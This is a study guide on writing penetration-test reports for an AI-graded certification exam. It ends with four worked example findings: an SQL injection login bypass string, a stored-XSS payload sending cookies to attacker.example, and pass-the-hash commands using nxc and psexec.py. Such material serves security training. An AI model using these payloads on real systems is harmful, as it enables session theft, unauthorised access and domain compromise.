# Report Writing (PT1)

On PT1 the **report is graded, and it's a large part of your result** — an AI grader reviews what you submit, so findings you can't clearly explain don't score. A brilliant compromise written up badly fails; a modest compromise written up clearly passes. Treat the report as half the exam, not an afterthought. This note is a practical template to write against.

> **PT1 reality:** you must _explain the mechanism_ of everything you did. Pasting raw tool output (a Metasploit run, a `linpeas` dump) with no explanation loses marks — the grader can't tell you understood it. For every finding, show what you did, why it worked, and how to fix it.

---

## How PT1 Actually Grades the Report

The sections below teach how to write a _good_ report in general (and mirror THM's "Writing Pentest Reports" room, which is the exam's source material). But the PT1 exam scores it in a specific, mechanical way — know this before you write.

- **Three separate reports** — you submit one report per exam section: **Web App**, **NetSec (network)**, and **Active Directory**. Write each section's report as you finish it, while it's fresh.
- **Reporting is roughly half your marks.** The pass mark is **750/1000**, and the per-finding write-up fields plus section summaries make up a large share of that — you cannot pass on exploitation alone.
- **Tie every finding to its flag.** Findings not associated with a captured flag may not be graded at all. Prioritise writing up the things you actually flagged.
- **Each finding is scored on set fields:**
    - **Web App / NetSec:** Vulnerability **ID/name** (identify the right vulnerability) · **CVSS** score · **Description** · **Remediation**. The flag itself is submitted separately, not written into prose.
    - **Active Directory:** **no Vulnerability ID or CVSS required** — description and remediation still earn the points. (Fits the vault: AD findings are attack-chain steps, not CVE-style issues.)
- **Each section has a Summary worth ~20 points** — non-technical: what you did, the scope, what you found, the business impact (the four summary questions below).
- **CVSS: use a calculator, don't eyeball it.** Accurate = full points, slightly off = partial, wrong = zero. This is a banking app in the lab, so valid findings are rarely "Low/Medium" — expect **High/Critical**.
- **Write for the AI grader: keywords + clarity + correctness over formatting.** It looks for the right technical terms per finding, so name the vulnerability class and the root-cause fix explicitly (e.g. "parameterised queries", "output encoding", "LAPS"). Don't attempt prompt injection — assume it's been tested for.
- **Include the exploitation steps**, not just the conclusion — for web, the URL, the action, and the modified **request/response**; for network/AD, the exact **commands**. Record these as you go so the write-up is easy afterward.

---

## Know Your Three Audiences

A report speaks to three groups at once, and each section is weighted toward one of them:

|Audience|Who|Share of report|They want to know|
|---|---|---|---|
|**Technical**|Developers / IT / sysadmins who fix it|**70–90%**|Root cause, how to reproduce, exactly how to remediate|
|**Security**|The team that commissioned the test, prioritises fixes|**10–20%**|Which risks to fix first, attack chains, systemic themes|
|**Business**|Non-technical, pays for the test|**5–10%**|Real-world business impact, in plain terms, and what it costs to fix|

> "Security must enable business, not fight against it." The business reader doesn't want payloads — they want: _if we don't fix this, what actually happens to us?_

---

## Report Structure

Three main sections, each aimed at an audience:

|Section|For|Contains|
|---|---|---|
|**Summary**|Business + Security|High-level: what was tested, what was found, why it matters — in business terms.|
|**Vulnerability Write-Ups**|Technical|The technical heart — every finding, how to reproduce, how to fix. The biggest section.|
|**Appendices**|Security|Supporting detail: scope coverage, methodology, leftover artefacts.|

### The Summary

Write it so a non-technical reader can answer four questions:

1. **What did we test?**
2. **What did we find?**
3. **What does it mean** for the business/system?
4. **What should we do next?**

Cover four things: **Overview** (what/scope/goals/coverage) → **Results** (what was found, categories of issues) → **Impact** (real-world consequence if unaddressed) → **Remediation Direction** (high-level: big investment or quick fixes?).

> **Write the summary last.** You can't summarise findings you haven't written up yet.

When one summary can't serve both business and security readers, split it:

- **Executive Summary** — business stakeholders, no jargon, overall posture + key concerns + immediate actions.
- **Findings & Recommendations** — the security team: vulnerability themes and **attack chains**. Each vuln is rated _in isolation_, but two low-risk issues chained can be high-impact — this is where you flag that and help them re-prioritise.

### Vulnerability Write-Ups

The largest section, written for whoever fixes the issues. Use a consistent structure per finding:

|Field|What goes in it|
|---|---|
|**Title**|Short and descriptive — e.g. _"Unauthenticated SQL Injection in Login Form"_|
|**Risk Rating**|Rate **in isolation** (as if no other vuln existed), using the client's matrix or **CVSS**.|
|**Summary**|One-plain-language paragraph: what it is, potential impact.|
|**Background**|Context on the vuln for non-experts — the root cause, so the dev understands _why_ it happens.|
|**Technical Details & Evidence**|Where/how found: requests, responses, payloads, screenshots, code. Enough to **reproduce**.|
|**Impact**|What an attacker could _realistically_ do **in this specific system** (not a textbook line).|
|**Remediation Advice**|Clear steps that fix the **root cause**, not just mitigate. Tailor to their tech stack.|
|**References**|_(Optional)_ vendor docs / guidance.|

**Two things that separate a good write-up from a copy-paste one:**

- **Contextualise the impact.** The textbook says "XSS steals the session cookie" — but if the app uses tokens, is the impact the same? Say what the attacker gets _here_. A hospital system → patient data; an e-commerce site → transactions.
- **Fix the root cause, not the symptom.** For SQLi, input sanitisation _mitigates_ but **parameterised queries** _resolve_ it. Lead with the root-cause fix; offer defence-in-depth as an _addition_, explicitly noting it can't stand alone. If you know their stack (e.g. C# + MS SQL), show the fix _in that stack_.

> **The "golden thread":** once you internalise this structure, a good write-up flows so the reader always knows what it is, how it was found, what it means, and what to do — even without rigid headings. But keep explicit sections when the report feeds vulnerability-management software, or when in doubt. Tailor to the client.

### Appendices (your audit trail)

No fixed format, but always aim to include:

- **Assessment Scope** — how close the test got to the agreed scope (Rules of Engagement). If you only covered 80%, say so — it tells security what still needs testing.
- **Assessment Artefacts** — anything you changed or left behind (an uploaded webshell, a created user). Says what it is, why it's potentially dangerous, and **how to remove it** — so a leftover test file isn't "discovered" as a real incident two years later.

---

## Writing Style

Report = formal business document. The AI grader and real clients both reward clean, professional writing.

- **Past tense** — "The vulnerability _was discovered_ during authentication testing."
- **No first person** — avoid _I / we / our / us_. Write as a neutral observer. ("The attacker gained unauthorised access," not "we broke in.")
- **Be objective** — facts only; no exaggeration, emotion, or guessing at intent.
- **Be formal** — no slang, no jokes, no "we pwned the login page." No contractions.
- **Be consistent** — same terms, spelling, and formatting throughout (pick one of "log in"/"login" and stick to it).
- **Mask sensitive data** — never include real passwords/PII unless authorised; blur sensitive parts of screenshots.

---

## PT1 Submission Checklist

- [ ] **A report per section** — Web App, NetSec, AD — each with its own findings + summary.
- [ ] Every finding is **tied to a flag** you captured (unflagged findings may not be graded).
- [ ] Each finding has: **Vulnerability ID/name** · **CVSS** (from a calculator — not AD) · Summary/Description · Background · **Evidence that reproduces it** (request/response or commands) · contextualised Impact · **root-cause** Remediation.
- [ ] Remediation names the **root-cause fix keyword** explicitly (parameterised queries / output encoding / LAPS / etc.) — the AI grader looks for it.
- [ ] CVSS accurate (banking app → usually High/Critical, rarely Low/Medium).
- [ ] Section **Summary** (~20 pts) written **last**: what/scope/found/business impact, in plain terms.
- [ ] Every step is **explained**, not raw tool output dumped in — the grader needs to see you understood it.
- [ ] Impact is specific to _this_ target, not a textbook line.
- [ ] Past tense, no first person, objective, consistent, sensitive data masked.
- [ ] Read through once before submitting. (Don't try prompt injection on the grader.)

---

## Example Write-Ups

Four worked examples across the kinds of findings PT1 covers. Note how each **Impact** is tied to the specific system, and each **Remediation** leads with the root-cause fix.

---

### 1. SQL Injection (web — authentication bypass)

**Title:** Unauthenticated SQL Injection in Login Form

**Risk Rating:** High (CVSS 3.1 Base: 8.6)

**Summary:** An unauthenticated SQL injection vulnerability was identified in the login form of the TryBankMe application, allowing authentication bypass and potential extraction of customer data.

**Background:** SQL injection occurs when user input is included in a SQL query without parameterisation, so the interpreter cannot separate the command from the input — allowing an attacker to inject into the query itself. It is commonly used to bypass authentication or extract data.

**Technical Details & Evidence:** The login form at `/login` was vulnerable via the `username` field. The intercepted request `username=' OR 1=1--&password=x` returned `HTTP/1.1 302 Found` with a redirect to `/dashboard` and a valid session cookie, confirming authentication bypass.

**Impact:** An attacker could authenticate as any user without valid credentials. The injection point could further be leveraged (e.g. error-based) to enumerate database contents.

**Remediation Advice:** Parameterised queries should be used for all database operations involving user input (e.g. `SqlCommand` with `command.Parameters.AddWithValue(...)` in .NET/MS SQL), so the engine cannot confuse command and input. Input validation may be added as defence-in-depth but must not be relied on alone.

**References:** OWASP SQL Injection Prevention Cheat Sheet.

---

### 2. Stored Cross-Site Scripting (web — impact depends on context)

**Title:** Stored Cross-Site Scripting in Support Ticket Comments

**Risk Rating:** High (CVSS 3.1 Base: 8.0)

**Summary:** A stored XSS vulnerability was identified in the support-ticket comment field. Input submitted by a standard user was rendered unsanitised in the staff console, allowing attacker-controlled JavaScript to execute in the browser of any staff member who viewed the ticket.

**Background:** Cross-site scripting occurs when untrusted input is included in an HTML response without being encoded for its output context. The browser then interprets the injected data as executable script. In the stored variant, the payload is saved server-side and runs against every user who later views the affected page.

**Technical Details & Evidence:** A ticket was created via `POST /tickets` with the comment body set to `<script>fetch('https://attacker.example/c?'+document.cookie)</script>`. When a staff account opened the ticket at `/staff/tickets/4812`, the payload executed and issued the outbound request, confirming script execution in the staff origin.

**Impact:** Because the application's session cookie is **not** marked `HttpOnly`, the injected script can read `document.cookie` and exfiltrate the staff session token, enabling session hijacking of a higher-privileged staff account. Had the cookie been `HttpOnly`, the realistic impact would shift to forced actions in the staff context rather than direct token theft — the rating reflects the token being reachable.

**Remediation Advice:** User-supplied input should be **output-encoded for the HTML context** at the point of rendering (e.g. the templating engine's contextual auto-escaping), which addresses the root cause. As defence-in-depth, set the session cookie to `HttpOnly` and deploy a restrictive `Content-Security-Policy`; these reduce impact but must not replace output encoding.

**References:** OWASP Cross-Site Scripting Prevention Cheat Sheet.

---

### 3. Insecure Direct Object Reference (web — broken access control)

**Title:** IDOR Allowing Access to Other Users' Statements

**Risk Rating:** High (CVSS 3.1 Base: 7.7)

**Summary:** An insecure direct object reference was identified in the statement-download feature. An authenticated user could retrieve the account statements of other customers by altering a numeric identifier in the request, with no ownership check enforced server-side.

**Background:** Authorisation checks must be enforced on the server for every request. When an endpoint trusts a client-supplied identifier to locate a resource but does not verify that the requesting user owns that resource, any authenticated user can reach data belonging to others by changing the identifier.

**Technical Details & Evidence:** Logged in as a low-privileged customer (`user_id=1033`), the request `GET /api/statements?account_id=1034` returned the full statement PDF for a different customer. Incrementing and decrementing `account_id` returned further customers' statements, confirming the server performed no ownership validation.

**Impact:** An attacker with any valid customer account could enumerate `account_id` values and download every customer's banking statements, exposing names, balances, and transaction history — a significant confidentiality breach and a likely data-protection incident for a financial institution.

**Remediation Advice:** The server should enforce an **ownership check on every request**, confirming the authenticated session owns the requested `account_id` before returning data (object-level authorisation). Using unpredictable identifiers such as UUIDs raises the bar but does not replace the authorisation check and must not be the sole control.

**References:** OWASP Broken Access Control / IDOR guidance.

---

### 4. Reused Local Administrator Password (infrastructure — lateral movement)

**Title:** Shared Local Administrator Password Enabling Domain-Wide Lateral Movement

**Risk Rating:** High (CVSS 3.1 Base: 8.0)

**Summary:** The built-in local Administrator account shared an identical password (and therefore NTLM hash) across multiple workstations and servers. Recovery of the hash from a single host allowed authentication to other hosts via pass-the-hash, enabling lateral movement toward the domain's privileged accounts.

**Background:** When the same local Administrator password is configured on many machines, its NTLM hash is identical on each. Because NTLM authentication uses the hash directly, an attacker who recovers it from one host can authenticate to every other host where it is valid, without cracking the password. Microsoft's LAPS exists specifically to prevent this reuse.

**Technical Details & Evidence:** The local Administrator NTLM hash was recovered from the SAM database of a compromised workstation. Spraying it across the subnet confirmed reuse: `nxc smb 192.168.13.0/24 -u Administrator -H <nt-hash> --local-auth` returned `(Pwn3d!)` on multiple hosts. A SYSTEM shell was obtained on one of these via `psexec.py -hashes :<nt-hash> Administrator@<target>`, where a cached Domain Administrator credential was subsequently recovered.

**Impact:** A single recovered hash granted administrative access to multiple hosts. One of these held a Domain Administrator's cached credentials, providing a direct path to full domain compromise — turning the compromise of one workstation into control of the entire Active Directory environment.

**Remediation Advice:** Windows **LAPS** should be deployed to assign a unique, automatically rotated local Administrator password to every domain-joined host, which removes the shared-hash reuse at its root. In addition, local administrative rights should follow least privilege and a tiered administration model, and Credential Guard should be enabled to prevent credential material being recovered from memory; these are supporting controls and do not replace LAPS.

**References:** Microsoft Windows LAPS documentation.